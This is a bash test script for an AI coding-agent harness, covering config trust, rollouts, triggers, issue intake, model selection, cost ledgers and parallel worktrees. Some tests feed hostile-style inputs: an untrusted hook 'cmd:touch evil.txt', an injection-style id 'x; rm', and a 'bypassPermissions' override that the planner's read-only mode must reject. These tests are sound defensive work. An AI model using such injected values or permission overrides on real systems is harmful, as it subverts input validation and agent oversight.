check "a failing hook never stops the loop"   'grep -q "^NEXT=continue$" <<<"$OUT" && grep -q "hook for .session_ended. failed" $LOGD/h.err'
check "hook output is logged"                 'grep -q "feature_failed" .harness/sessions/hooks.log'
rm -f hook-env.txt; jq '.hooks.feature_failed=["cmd:touch evil.txt"]' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
check "adding a hook revokes trust"           '! $S trust status >/dev/null 2>&1 && out_has "feature_failed: cmd:touch evil.txt" $S trust show'
$S begin >/dev/null 2>&1; $FL fail F002 "x" >/dev/null; $S end >/dev/null 2>$LOGD/h2.err
check "hooks do not run on untrusted config"  '[[ ! -f evil.txt ]] && grep -q "skipped (config not trusted)" $LOGD/h2.err'
git checkout -q .harness/config.json 2>/dev/null; $S trust accept >/dev/null
echo '{"add":[{"description":"more","steps":["x"]}]}' | .harness/backlog.sh propose --by planner --reason "more stuff" >/dev/null 2>&1; .harness/backlog.sh approve P001 >/dev/null 2>&1
check "backlog emits proposal events"         'jq -e "select(.event==\"proposal_filed\" and .by==\"planner\")" .harness/events.jsonl >/dev/null && jq -e "select(.event==\"proposal_approved\" and .proposal==\"P001\")" .harness/events.jsonl >/dev/null'

echo "phase 3: status --json and doctor"
new_project 3
S=.harness/step.sh; FL=.harness/feature-list.sh
$FL ask F003 "which db?" >/dev/null
echo '{"add":[{"description":"y","steps":["z"]}]}' | .harness/backlog.sh propose --reason "why" >/dev/null 2>&1
$S begin --new-run >/dev/null 2>&1; $S ledger add coder --cost 0.4 >/dev/null
J="$(.harness/status.sh --json)"
check "status --json is valid and versioned"  'jq -e ".schema == 1 and .initialized" <<<"$J" >/dev/null'
check "status --json counts features"         'jq -e ".features.total == 3 and .features.todo == 2 and .features.needs_human == 1" <<<"$J" >/dev/null'
check "status --json lists work and state"    'jq -e ".next.id == \"F001\" and .questions[0].id == \"F003\" and .proposals_pending[0].id == \"P001\" and .session.in_progress == true and .spend.cost_usd == 0.4 and .last_event.event == \"session_started\"" <<<"$J" >/dev/null'
$S end >/dev/null 2>&1
check "status --json outside a harness"       '(cd "$(mktemp -d)" && "$ROOT/scripts/harness-status.sh" --json | jq -e ".initialized == false" >/dev/null)'
check "doctor: healthy project passes"        '.harness/doctor.sh >$LOGD/d1.log 2>&1 && grep -q "doctor: healthy" $LOGD/d1.log'
check "doctor reports questions and proposals" 'grep -q "wait for your answer" $LOGD/d1.log && grep -q "await approval" $LOGD/d1.log'
set_trusted_cfg '.pipeline += [{name:"review", use:"agent:pr-review-toolkit:code-reviewer"}] | .hooks = {bogus_event: ["cmd:true"]}'
FH="$(mktemp -d)"
check "doctor: missing required plugin agent fails" '! HOME="$FH" .harness/doctor.sh >$LOGD/d2.log 2>&1 && grep -q "✗ review: plugin agent pr-review-toolkit:code-reviewer not installed" $LOGD/d2.log'
check "doctor: unknown hook event warns"      'grep -q "unknown event .bogus_event" $LOGD/d2.log'
mkdir -p "$FH/.claude/plugins/cache/mkt/pr-review-toolkit/1.0.0/agents" && touch "$FH/.claude/plugins/cache/mkt/pr-review-toolkit/1.0.0/agents/code-reviewer.md"
check "doctor: installed plugin agent resolves" 'HOME="$FH" .harness/doctor.sh >$LOGD/d3.log 2>&1; grep -q "✓ review: plugin agent pr-review-toolkit:code-reviewer" $LOGD/d3.log'
set_trusted_cfg '.pipeline[-1].optional = true | .pipeline += [{name:"sec", use:"skill:security-review"}]'
check "doctor: optional/unresolved skills only warn" 'HOME="$(mktemp -d)" .harness/doctor.sh >$LOGD/d4.log 2>&1 && grep -q "! review (optional)" $LOGD/d4.log && grep -q "! sec: security-review not found on disk" $LOGD/d4.log'
check "doctor: stale wrapper is a problem"    'sed -i.bak "s#$ROOT#/nonexistent#g" .harness/step.sh; ! HOME="$(mktemp -d)" CLAUDE_PLUGIN_ROOT= .harness/doctor.sh >$LOGD/d5.log 2>&1; grep -q "wrappers point at a missing plugin copy" $LOGD/d5.log'
"$ROOT/scripts/harness-setup.sh" --refresh >/dev/null
check "loop-design skill ships with the plugin" 'head -5 "$ROOT/skills/loop-design/SKILL.md" | grep -q "^name: loop-design$"'

echo "phase 4: rollout levels"
new_project 2
S=.harness/step.sh
BASE_BR="$(git branch --show-current)"; BASE_HEAD="$(git rev-parse HEAD)"
OUT="$($S begin --new-run --rollout L2)"
RB="$(sed -n 's/^BRANCH=//p' <<<"$OUT")"
check "L2 starts a harness/run-* branch"      '[[ "$RB" == harness/run-* && "$(git branch --show-current)" == "$RB" ]] && grep -q "^BASE=$BASE_BR$" <<<"$OUT"'
check "base branch is recorded in git config" '[[ "$(git config branch.$RB.harnessBase)" == "$BASE_BR" ]]'
$S end >/dev/null 2>&1; $S unlock >/dev/null
check "a new L2 run resumes the run branch"   'OUT2="$($S begin --new-run --rollout L2)"; grep -q "^BRANCH=$RB$" <<<"$OUT2" && [[ "$(git branch --show-current)" == "$RB" ]]'
$S end >/dev/null 2>&1
git checkout -q "$BASE_BR"
check "switching branches mid-run stops (code 12)" 'out_has "^CODE=12$" $S begin && out_has "git checkout $RB" $S begin'
git checkout -q "$RB"; $S unlock >/dev/null
new_project 3
BASE_BR="$(git branch --show-current)"; BASE_HEAD="$(git rev-parse HEAD)"
.harness/run.sh --rollout L2 >$LOGD/r2.log 2>&1
RB="$(git branch --show-current)"
check "headless L2: features done on the run branch" '[[ "$RB" == harness/run-* ]] && .harness/feature-list.sh done && grep -q "working on branch $RB" $LOGD/r2.log'
check "headless L2: base branch untouched"    '[[ "$(git rev-parse "$BASE_BR")" == "$BASE_HEAD" ]]'
check "L2 summary explains review and merge"  'grep -q "## Rollout L2" .harness/last-run.md && grep -q "git merge $RB" .harness/last-run.md'
new_project 2
BASE_BR="$(git branch --show-current)"; BASE_HEAD="$(git rev-parse HEAD)"
set_trusted_cfg '.rollout = "L1"'
BASE_HEAD="$(git rev-parse HEAD)"
.harness/run.sh >$LOGD/r1.log 2>&1
SB="$(git for-each-ref --format='%(refname:short)' 'refs/heads/harness/shadow-*' | head -n1)"
check "L1 (from config) works on a shadow branch" '[[ -n "$SB" ]] && [[ "$(git rev-list --count "$BASE_BR..$SB")" -ge 2 ]]'
check "L1 switches back to the base branch"   '[[ "$(git branch --show-current)" == "$BASE_BR" && "$(git rev-parse HEAD)" == "$BASE_HEAD" ]]'
check "L1 leaves a report"                    'grep -q "## Rollout L1" .harness/last-run.md && grep -q "Shadow run on branch" .harness/last-run.md && ! .harness/feature-list.sh done'
check "--rollout is validated"                '! .harness/step.sh begin --new-run --rollout L4 >/dev/null 2>&1 && ! .harness/run.sh --rollout x >/dev/null 2>&1'
P="$(mktemp -d)"; cd "$P"; git init -q; git config user.email t@t; git config user.name t; "$ROOT/scripts/harness-setup.sh" >/dev/null 2>&1
jq -n '{project:"t",features:[{id:"F001",description:"a",steps:["x"],passes:false}]}' > .harness/feature_list.json; printf '#!/bin/bash\nexit 0\n' > .harness/init.sh; chmod +x .harness/init.sh
check "L2 needs a commit (code 12)"           'out_has "^CODE=12$" .harness/step.sh begin --new-run --rollout L2'
# push + PR with a local bare remote and a stub gh
new_project 1
BASE_BR="$(git branch --show-current)"
REMOTE="$(mktemp -d)"; git init -q --bare "$REMOTE"; git remote add origin "$REMOTE"
BIN="$(mktemp -d)"; printf '#!/bin/bash\necho "$*" >> %s/gh.args\necho https://github.com/o/r/pull/7\n' "$LOGD" > "$BIN/gh"; chmod +x "$BIN/gh"
set_trusted_cfg '.rollout_pr = true'
PATH="$BIN:$PATH" .harness/run.sh --rollout L2 >$LOGD/r3.log 2>&1
RB="$(git branch --show-current)"
check "L2 pushes the run branch"              'git --git-dir="$REMOTE" rev-parse --verify -q "refs/heads/$RB" >/dev/null'
check "L2 opens a PR against the base"        'grep -q "pr create --base $BASE_BR --head $RB" $LOGD/gh.args && grep -q "pull/7" .harness/last-run.md && jq -e "select(.event==\"pr_opened\")" .harness/events.jsonl >/dev/null'
check "rollout_pr is part of trust"           'jq ".rollout_pr=false" .harness/config.json > .harness/c && mv .harness/c .harness/config.json; ! .harness/step.sh trust status >/dev/null 2>&1'

echo "phase 4: refused runs keep the other loop's lock"
new_project 1
S=.harness/step.sh
$S begin --new-run >/dev/null
OUT="$($S begin --new-run)"
check "second loop refused (code 7)"          'grep -q "^CODE=7$" <<<"$OUT"'
$S summary "$(sed -n 's/^REASON=//p' <<<"$OUT")" 7 >$LOGD/s7.log
check "refusal summary does not remove the lock" '[[ -f .harness/.lock ]] && grep -q "Run not started" $LOGD/s7.log && out_has "^CODE=7$" $S begin --new-run'
check "refusal is an event, not run_ended"    'jq -e "select(.event==\"run_refused\" and .code==\"7\")" .harness/events.jsonl >/dev/null && ! jq -e "select(.event==\"run_ended\")" .harness/events.jsonl >/dev/null'
$S unlock >/dev/null

echo "phase 4: notify, triggers, intake"
new_project 1
check "setup --notify adds hooks, keeps trust" '"$ROOT/scripts/harness-setup.sh" --notify >/dev/null && jq -e ".hooks.needs_human == [\"cmd:.harness/notify.sh\"] and .hooks.run_ended == [\"cmd:.harness/notify.sh\"]" .harness/config.json >/dev/null && .harness/step.sh trust status >/dev/null 2>&1 && [[ -x .harness/notify.sh ]]'
check "setup --notify is idempotent"          '"$ROOT/scripts/harness-setup.sh" --notify >/dev/null && [[ "$(jq ".hooks.needs_human|length" .harness/config.json)" == 1 ]]'
check "notify formats needs_human"            '[[ "$(NOTIFY_DRY_RUN=1 HARNESS_EVENT=needs_human HARNESS_FEATURE=F003 HARNESS_QUESTION="which db?" .harness/notify.sh)" == "NOTIFY: Harness needs you ($(basename "$PWD")) | F003: which db?" ]]'
check "notify formats run_ended"              'NOTIFY_DRY_RUN=1 HARNESS_EVENT=run_ended HARNESS_REASON="complete: all features pass" .harness/notify.sh | grep -q "Harness run ended.*complete"'
T=.harness/trigger.sh
check "trigger cron: default L1, 3 sessions, every 2h" 'out_has "^0 \*/2 \* \* \* cd .* ./.harness/run.sh --rollout L1 --max-sessions 3 >> .harness/sessions/trigger.log" $T cron'
check "trigger cron: minutes / daily / weekly" 'out_has "^\*/30 \* \* \* \*" $T cron --every 30m && out_has "^0 3 \* \* \* " $T cron --every daily && out_has "^0 3 \* \* 1 " $T cron --every weekly'
check "trigger cron: bad interval rejected"   '! $T cron --every 90m >/dev/null 2>&1 && ! $T cron --every soon >/dev/null 2>&1'
check "trigger launchd writes a plist"        '$T launchd --every 1h --rollout L2 >$LOGD/t1.log && P1="$(ls .harness/triggers/*.plist)" && grep -q "<integer>3600</integer>" "$P1" && grep -q "rollout L2" "$P1" && grep -q "launchctl load" $LOGD/t1.log'
check "trigger files are git-ignored"         'grep -qxF "triggers/" .harness/.gitignore'
check "trigger github writes a workflow"      '$T github --cron "15 4 * * *" --on-failure "CI tests" --rollout L2 --plugin-repo me/wreck-it-ralph >/dev/null && W=.github/workflows/wreck-it-ralph.yml && grep -q "cron: \"15 4 \* \* \*\"" $W && grep -q "workflows: \[\"CI tests\"\]" $W && grep -q "repository: me/wreck-it-ralph" $W && grep -q -- "--rollout L2" $W && ! grep -q "__" $W'
check "trigger github refuses overwrite and L3" '! $T github >/dev/null 2>&1 && ! $T github --force --rollout L3 >/dev/null 2>&1 && $T github --force >/dev/null && ! grep -q "workflow_run:" .github/workflows/wreck-it-ralph.yml'
check "trigger loop prints a /loop command"   'out_has "/loop 2h /wreck-it-ralph:run --rollout L1 --max-sessions 3" $T loop'
rm -rf .github
GHB="$(mktemp -d)"
cat > "$GHB/gh" <<'GH'
#!/bin/bash
echo "$*" >> "$GH_ARGS_LOG"
echo '[{"number":12,"title":"Export CSV","body":"please add csv export","url":"https://github.com/o/r/issues/12"},{"number":13,"title":"Ignore me","body":null,"url":"https://github.com/o/r/issues/13"}]'
GH
chmod +x "$GHB/gh"
I=.harness/intake.sh
check "intake github lists new issues"        'J="$(GH_ARGS_LOG=$LOGD/gh2.args PATH="$GHB:$PATH" $I github --label todo --limit 5)"; jq -e "length == 2 and .[0].source == \"github#12\" and .[1].body == \"\"" <<<"$J" >/dev/null && grep -q -- "--label todo --limit 5" $LOGD/gh2.args'
$I mark github#12 P001 >/dev/null
check "intake skips imported issues"          'J="$(GH_ARGS_LOG=$LOGD/gh2.args PATH="$GHB:$PATH" $I github)"; jq -e "length == 1 and .[0].number == 13" <<<"$J" >/dev/null && out_has "^github#12	P001" $I list'
check "intake validates ids and repo"         '! $I mark "x; rm" >/dev/null 2>&1 && ! PATH="$GHB:$PATH" $I github --repo "bad repo" >/dev/null 2>&1'
echo '{"add":[{"description":"csv","steps":["x"],"verify":["npm test -- csv"]}]}' | .harness/backlog.sh propose --by intake:github#12 --reason "Export CSV" >/dev/null 2>&1
check "approving intake proposals warns about verify commands" '.harness/backlog.sh approve P001 >/dev/null 2>$LOGD/ia.err; grep -q "derived from an external issue" $LOGD/ia.err && grep -q "npm test -- csv" $LOGD/ia.err'

echo "phase 5: per-step model, stop.sh, memory"
new_project 1
S=.harness/step.sh
set_trusted_cfg '.pipeline[1].model = "haiku"'
check "spawn-info reports a per-step model"   'out_has "^MODEL=haiku$" $S spawn-info tester && out_has "^MODEL=sonnet$" $S spawn-info coder'
check "per-step model is part of trust"       'jq ".pipeline[1].model=\"opus\"" .harness/config.json > .harness/c && mv .harness/c .harness/config.json; ! $S trust status >/dev/null 2>&1'
$S trust accept >/dev/null; git add -A; git commit -qm m >/dev/null
FAKE_ARGS_LOG=$LOGD/m.args .harness/run.sh >/dev/null 2>&1
check "headless passes the step model"        'grep -q -- "--model opus" $LOGD/m.args && grep -q -- "--model sonnet" $LOGD/m.args'
new_project 1
printf '#!/bin/bash\necho stopped > stopped.txt\n' > .harness/stop.sh; chmod +x .harness/stop.sh; echo stopped.txt >> .gitignore
check "stop.sh needs trust"                   '! .harness/step.sh trust status >/dev/null 2>&1 && out_has "echo stopped" .harness/step.sh trust show'
"$ROOT/scripts/harness-setup.sh" --finalize >/dev/null 2>&1
check "finalize trusts the initializer's stop.sh" '.harness/step.sh trust status >/dev/null 2>&1'
.harness/run.sh >/dev/null 2>&1
check "the gate runs stop.sh when a run ends" '[[ "$(cat stopped.txt)" == stopped ]]'
check "learnings.md is scaffolded"            '[[ -f .harness/learnings.md ]] && grep -q "curator" .harness/learnings.md'
check "curator is in the default pipeline"    'jq -e "any(.pipeline[]; .agent == \"curator\" and .every == 10)" .harness/config.json >/dev/null && [[ -f "$ROOT/agents/curator.md" ]]'
check "agents read learnings first"           'grep -q "learnings.md" "$ROOT/agents/coder.md" && grep -q "learnings.md" "$ROOT/agents/tester.md" && grep -q "learnings.md" "$ROOT/agents/planner.md"'
new_project 1
S=.harness/step.sh
set_trusted_cfg '.progress_max_kb = 1'
{ for i in $(seq 1 120); do printf '## Session %s\nline a\nline b\n\n' "$i"; done; } >> .harness/progress.md; git add -A; git commit -qm big >/dev/null
$S begin --new-run >/dev/null 2>&1; $S end >/dev/null 2>$LOGD/rot.err
check "progress.md rotates past progress_max_kb" '[[ -f .harness/progress/archive-001.md ]] && [[ "$(wc -l < .harness/progress.md | tr -d " ")" -le 160 ]] && grep -q "Session 120" .harness/progress.md && grep -q "Session 1$" .harness/progress/archive-001.md'
check "rotation splits at an entry heading"   'sed -n 5p .harness/progress.md | grep -q "^## Session"'
check "rotation is committed"                 '[[ -z "$(git status --porcelain)" ]] && git ls-files .harness/progress | grep -q archive-001.md'

echo "phase 6: per-role models and planner plan mode"
new_project 1
S=.harness/step.sh
check "template ships per-role models"        'jq -e ".agents.planner.model == \"opus\" and .agents.coder.model == \"sonnet\" and .agents.curator.model == \"haiku\"" .harness/config.json >/dev/null'
check "agent-info planner is read-only plan"  'out_has "^PERMISSION_MODE=plan$" $S agent-info planner && out_has "^READ_ONLY=true$" $S agent-info planner && out_has "^MODEL=opus$" $S agent-info planner'
set_trusted_cfg '.agents.planner.permission_mode = "bypassPermissions" | .model = "haiku" | .agents.planner.model = "" | .agents.coder.model = "inherit"'
check "planner plan mode cannot be overridden" 'out_has "^PERMISSION_MODE=plan$" $S agent-info planner && ! out_has "bypass" $S agent-info planner'
check "role falls back to the global model"   'out_has "^MODEL=haiku$" $S agent-info planner'
check "inherit means no model flag"           '! out_has "^MODEL=" $S agent-info coder'
check "agents block is part of trust"         'jq ".agents.coder.model=\"opus\"" .harness/config.json > .harness/c && mv .harness/c .harness/config.json; ! $S trust status >/dev/null 2>&1'
check "planner has read-only tools"          'grep -q "^tools: Read, Grep, Glob$" "$ROOT/agents/planner.md"'
new_project 1
cat > $LOGD/fake-plan.sh <<'EOP'
#!/bin/bash
if [[ "${1:-}" == "--help" ]]; then echo "  --output-format <format>"; exit 0; fi
printf '%s\n' "$*" >> "$FAKE_ARGS_LOG"; cat > "$FAKE_ARGS_LOG.in"
jq -n --arg r $'Plan:\n```json\n{"add":[{"description":"planned thing","steps":["x"]}]}\n```\n' '{type:"result",result:$r,total_cost_usd:0.1}'
EOP
chmod +x $LOGD/fake-plan.sh
CLAUDE_BIN=$LOGD/fake-plan.sh FAKE_ARGS_LOG=$LOGD/p.args .harness/run.sh --plan "add a thing" >/dev/null 2>&1
check "run.sh --plan uses plan mode and the planner model" 'grep -q -- "--permission-mode plan" $LOGD/p.args && grep -q -- "--model opus" $LOGD/p.args && grep -q -- "--allowedTools Read,Grep,Glob" $LOGD/p.args'
check "run.sh --plan files a pending proposal" 'out_has "P001" .harness/backlog.sh list'
check "run.sh --plan tells the planner it cannot ask" 'grep -q "cannot ask questions" $LOGD/p.args.in'
cat > $LOGD/fake-q.sh <<'EOP'
#!/bin/bash
if [[ "${1:-}" == "--help" ]]; then echo "  --output-format <format>"; exit 0; fi
cat >/dev/null
jq -n --arg r $'QUESTIONS:\n1. Which payment provider?\n' '{type:"result",result:$r,total_cost_usd:0.1}'
EOP
chmod +x $LOGD/fake-q.sh
new_project 1
CLAUDE_BIN=$LOGD/fake-q.sh .harness/run.sh --plan "add payments" > $LOGD/q.out 2>&1; QRC=$?
check "planner QUESTIONS are surfaced, nothing is filed" '[[ $QRC -eq 3 ]] && grep -q "Which payment provider" $LOGD/q.out && ! out_has "P001" .harness/backlog.sh list'
cat > $LOGD/fake-qd.sh <<'EOP'
#!/bin/bash
if [[ "${1:-}" == "--help" ]]; then echo "  --output-format <format>"; exit 0; fi
cat >/dev/null
jq -n --arg r $'QUESTIONS:\n1. Which currency?\n\nDRAFT:\n```json\n{"add":[{"description":"draft only","steps":["x"]}]}\n```\n' '{type:"result",result:$r,total_cost_usd:0.1}'
EOP
chmod +x $LOGD/fake-qd.sh
new_project 1
CLAUDE_BIN=$LOGD/fake-qd.sh .harness/run.sh --plan "add payments" > $LOGD/qd.out 2>&1; QDRC=$?
check "QUESTIONS with a DRAFT files nothing" '[[ $QDRC -eq 3 ]] && grep -q "Which currency" $LOGD/qd.out && ! out_has "P001" .harness/backlog.sh list'
check "/add asks inside the turn with AskUserQuestion" 'grep -q "AskUserQuestion" "$ROOT/commands/add.md" && grep -q "in this same turn" "$ROOT/commands/add.md"'
# listing it in allowed-tools can auto-answer the question without showing it, so it must stay out
check "/add does not pre-allow AskUserQuestion" '! grep "^allowed-tools:" "$ROOT/commands/add.md" | grep -q AskUserQuestion'
check "cli adapter strips one trailing newline, and the prompts say so" 'grep -q "sub(\"\\\\n\$\"; \"\")" "$ROOT/scripts/adapters/cli.sh" && grep -q "trailing newline" "$ROOT/agents/planner.md" && grep -q "trailing newline" "$ROOT/agents/initializer.md"'
check "planner prompt allows QUESTIONS only when it must" 'grep -q "^QUESTIONS:" <(sed -n "/3b/,/^4\./p" "$ROOT/agents/planner.md" | sed "s/.*\`QUESTIONS:\`/QUESTIONS:/") || grep -q "QUESTIONS" "$ROOT/agents/planner.md"'


echo "phase 6b: tester model, coder escalation, ledger report"
new_project 1
S=.harness/step.sh
check "tester defaults to opus"               'out_has "^MODEL=opus$" $S agent-info tester'
check "coder starts on its normal model"      'out_has "^MODEL=sonnet$" $S spawn-info coder && ! out_has "^ESCALATED=" $S spawn-info coder'
FID="$(.harness/feature-list.sh next | cut -f1)"
echo "{\"target\": \"$FID\", \"run\": 1}" > .harness/.step_state.json
.harness/feature-list.sh fail "$FID" "first attempt broke" >/dev/null 2>&1 || .harness/feature-list.sh claim "$FID" >/dev/null 2>&1
.harness/feature-list.sh fail "$FID" "first attempt broke" >/dev/null 2>&1
check "coder escalates after a failed attempt" 'out_has "^MODEL=opus$" $S spawn-info coder && out_has "^ESCALATED=true$" $S spawn-info coder'
set_trusted_cfg '.pipeline[0].model = "haiku"'
check "a step model pins and disables escalation" 'out_has "^MODEL=haiku$" $S spawn-info coder && ! out_has "^ESCALATED=" $S spawn-info coder'
set_trusted_cfg 'del(.pipeline[0].model) | .agents.coder.escalate_model = ""'
check "no escalate_model means no escalation"  'out_has "^MODEL=sonnet$" $S spawn-info coder'
$S ledger add coder --cost 0.5 --model opus --escalated >/dev/null; $S ledger add tester --cost 0.25 --model opus >/dev/null
check "ledger report groups by role and model" 'out_has "coder *opus *1 *1 " $S ledger report --all && out_has "TOTAL.* 0.75" $S ledger report --all'
check "ledger records model and escalated"    'jq -es "any(.[]; .agent == \"coder\" and .model == \"opus\" and .escalated == true)" .harness/ledger.jsonl >/dev/null'

echo "phase 6c: token report"
new_project 1
S=.harness/step.sh
echo '{"run": 1, "session": 1}' > .harness/.step_state.json
$S ledger add coder --model sonnet --input-tokens 1000 --output-tokens 200 --cache-creation 3000 --cache-read 50000 --ms 60000 >/dev/null
$S ledger add tester --model opus --tokens 8000 >/dev/null
check "ledger stores the token split"          'jq -es "any(.[]; .cache_creation_tokens == 3000 and .cache_read_tokens == 50000 and .output_tokens == 200)" .harness/ledger.jsonl >/dev/null'
check "TOKENS excludes cache reads"            'out_has "^TOKENS=12200$" $S ledger total && out_has "^CACHE_READ=50000$" $S ledger total'
check "report TOTAL = in + out + cache_new"    'out_has "coder *sonnet *1 *0 *1000 *200 *3000 *4200 *50000" $S ledger report'
check "report marks total-only entries"        'out_has "tester *opus .* 8000\*" $S ledger report && out_has "total only" $S ledger report'
check "report hides the cost column without cost" '! out_has "COST_USD" $S ledger report'
$S ledger add coder --model sonnet --cost 0.5 --input-tokens 10 --output-tokens 5 >/dev/null
check "report shows cost when some entry has it" 'out_has "COST_USD" $S ledger report'
check "report --by session lists the session"  'out_has "^SESSION " $S ledger report --by session && out_has "^1 *coder" $S ledger report --by session'
check "report rejects bad options"             '! $S ledger report --by nonsense >/dev/null 2>&1'

echo "phase 5: presets and brownfield"
SETUP="$ROOT/scripts/harness-setup.sh"
P="$(mktemp -d)"; cd "$P"; git init -q; $SETUP --preset library >/dev/null 2>&1
check "library preset: no tester, verify gate verifies" '[[ "$(jq -r "[.pipeline[].agent]|join(\",\")" .harness/config.json)" == coder,curator && "$(jq -r .preset .harness/config.json)" == library ]]'
P="$(mktemp -d)"; cd "$P"; git init -q; $SETUP --preset api >/dev/null 2>&1
check "api preset: tester without browser"    '[[ "$(jq -r "[.pipeline[].agent]|join(\",\")" .harness/config.json)" == coder,tester,curator && -z "$(jq -r .mcp_config .harness/config.json)" && "$(jq -r .preset .harness/config.json)" == api ]]'
for pr in data docs cli; do P="$(mktemp -d)"; cd "$P"; git init -q; $SETUP --preset $pr >/dev/null 2>&1; done
check "data/docs/cli presets are accepted"    '[[ "$(jq -r .preset .harness/config.json)" == cli ]]'
check "initializer knows presets and brownfield" 'grep -q "^## Presets" "$ROOT/agents/initializer.md" && grep -q "BROWNFIELD" "$ROOT/agents/initializer.md" && grep -q "\"source\": \"baseline\"" "$ROOT/agents/initializer.md" && grep -q -- "--brownfield" "$ROOT/commands/init.md"'
new_project 2
FL=.harness/feature-list.sh; S=.harness/step.sh
jq '.features[0].status="claimed" | .features[0].source="baseline"' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json; $FL lock >/dev/null; git add -A; git commit -qm base >/dev/null
$S begin --new-run >/dev/null 2>&1
check "baseline (claimed) features go to the tester first" 'out_has "awaiting verification: F001" $S task tester && out_has "Target feature: F002" $S task coder'
$S end >/dev/null 2>&1

echo "phase 5: parallel fan-out"
tagged_project() { # tags for F001..F00n
  new_project "$#"; local i=0 t
  for t in "$@"; do jq --argjson i $i --arg t "$t" 'if $t == "-" then . else .features[$i].tags = [$t] end' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json; i=$((i + 1)); done
  .harness/feature-list.sh lock >/dev/null; git add -A; git commit -qm tags >/dev/null
}
tagged_project api ui db api -
FL=.harness/feature-list.sh
check "batch takes features with disjoint tags" '[[ "$($FL batch 3 | tr "\n" " ")" == "F001 F002 F003 " ]]'
check "batch respects the worker limit"       '[[ "$($FL batch 2 | tr "\n" " ")" == "F001 F002 " ]]'
check "batch of 1 is no fan-out"              '[[ "$($FL batch 1 | tr "\n" " ")" == "F001 " ]]'
tagged_project - ui db
check "untagged target never fans out"        '[[ "$(.harness/feature-list.sh batch 3 | tr "\n" " ")" == "F001 " ]]'
new_project 4
jq '.features[0].tags=["cli","counting"] | .features[1].tags=["cli","counting"] | .features[2].tags=["cli","ranking"] | .features[3].tags=["cli"]' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json
check "a tag shared by every feature is ignored" '[[ "$(.harness/feature-list.sh batch 3 | tr "\n" " ")" == "F001 F003 " ]]'
tagged_project api ui db api
set_trusted_cfg '.parallel.max_workers = 3'
.harness/run.sh --max-sessions 1 >$LOGD/f1.log 2>&1
check "fan-out runs coders in parallel worktrees" 'grep -q "3 coders in parallel" $LOGD/f1.log && grep -q "merged: F001 F002 F003" $LOGD/f1.log'
check "merged features are verified and pass"  '.harness/feature-list.sh list | grep -c "	PASS	" | grep -qx 3 && [[ "$(st_of F004)" == TODO ]]'
check "worker code is merged into the main tree" '[[ -f src_F001.txt && -f src_F002.txt && -f src_F003.txt ]] && out_has "merge parallel work on F002" git log --oneline'
check "worktrees and worker branches are cleaned up" '[[ "$(git worktree list | wc -l | tr -d " ")" == 1 ]] && [[ -z "$(git branch --list "harness/wt-*")" ]] && [[ -z "$(git status --porcelain)" ]]'
check "spec stays locked after merges"        '.harness/feature-list.sh verify-lock'
check "per-worker logs and ledger entries"    '[[ -f .harness/sessions/001-coder-F002.log ]] && [[ "$(jq -s "[.[] | select(.agent==\"coder\")] | length" .harness/ledger.jsonl)" == 3 ]]'
check "fan-out events"                        'jq -e "select(.event==\"fanout_started\" and .features==\"F001 F002 F003\")" .harness/events.jsonl >/dev/null && jq -e "select(.event==\"fanout_merged\")" .harness/events.jsonl >/dev/null'
tagged_project api ui db
set_trusted_cfg '.parallel.max_workers = 2'
FAKE_MODE=conflict .harness/run.sh --max-sessions 1 >$LOGD/f2.log 2>&1
check "a conflicting worker is requeued, the other merges" 'grep -q "merged: F001" $LOGD/f2.log && grep -q "conflicts (retried later): F002" $LOGD/f2.log && [[ "$(st_of F001)" == PASS && "$(st_of F002)" == TODO ]]'
check "a merge conflict is not counted as a failure" '[[ "$(.harness/feature-list.sh failures F002)" == 0 ]] && jq -r ".features[1].notes" .harness/feature_list.json | grep -q "merge conflict with other parallel work"'
check "the conflicting branch is kept for reference" 'git branch --list "harness/wt-1-F002" | grep -q F002'
check "tree is clean after a conflict"        '[[ -z "$(git status --porcelain)" ]]'
check "a requeued feature is not fanned out as an extra worker" '[[ "$(.harness/feature-list.sh batch 2 | tr "\n" " ")" == "F002 " ]]'
.harness/run.sh --max-sessions 1 >$LOGD/f2b.log 2>&1
check "its kept branch is deleted once it passes" '[[ "$(st_of F002)" == PASS ]] && [[ -z "$(git branch --list "harness/wt-*-F002")" ]]'
tagged_project api ui db
set_trusted_cfg '.parallel.max_workers = 3'
FAKE_MODE=workerask .harness/run.sh --max-sessions 1 >$LOGD/f3.log 2>&1
check "a worker's question reaches the main tree" '[[ "$(st_of F002)" == NEEDS_HUMAN ]] && out_has "need an API key" .harness/feature-list.sh questions'
tagged_project api ui db
set_trusted_cfg '.parallel.max_workers = 3'
FAKE_MODE=workerpropose .harness/run.sh --max-sessions 1 >$LOGD/f4.log 2>&1
check "a worker's proposal is re-filed in the main tree" 'out_has "split F003 (from parallel worker F003)" .harness/backlog.sh list'
tagged_project api ui
S=.harness/step.sh
set_trusted_cfg '.parallel.max_workers = 2'
$S begin --new-run >/dev/null 2>&1; $S fanout plan >/dev/null 2>&1
echo wip > .harness/worktrees/F002/wip.txt
$S unlock >/dev/null; jq '.fanout = []' .harness/.step_state.json > .harness/st && mv .harness/st .harness/.step_state.json
$S begin --new-run >/dev/null 2>$LOGD/f5.err
check "a new run cleans up interrupted worktrees, keeping the work" 'grep -q "removed leftover worktree" $LOGD/f5.err && [[ ! -d .harness/worktrees/F002 ]] && out_has "interrupted worker leftovers" git log --oneline harness/wt-1-F002'
$S unlock >/dev/null
check "worktrees dir is git-ignored"          'grep -qxF "worktrees/" .harness/.gitignore'

# ---- evaluator calibration and the read-only tester ----
echo; echo "calibration + tester guard"
new_project 2
CAL=.harness/calibrate.sh
check "setup seeds known-answer cases"        '[[ -f .harness/calibration/cases.json ]] && [[ "$(jq ".cases | length" .harness/calibration/cases.json)" -ge 10 ]]'
check "calibrate run: seed cases all correct" '$CAL run --quiet >/dev/null'
$CAL record F001 pass fail --case "empty input accepted" --category invalid_input >/dev/null
$CAL record F002 fail pass --case "unicode name rejected" --category unicode >/dev/null
$CAL record F001 fail fail --case "regression caught" --category regression >/dev/null
check "report counts false positives and negatives" '[[ "$($CAL report --json | jq -c "[.false_positives, .false_negatives]")" == "[1,1]" ]]'
check "report --check fails on a false positive" '! $CAL report --check >/dev/null 2>&1'
check "regression detection rate is reported"   '[[ "$($CAL report --json | jq -r ".regression.detection_rate")" == 1 ]]'
check "record rejects a bad verdict"            '! $CAL record F001 maybe pass --case x >/dev/null 2>&1'
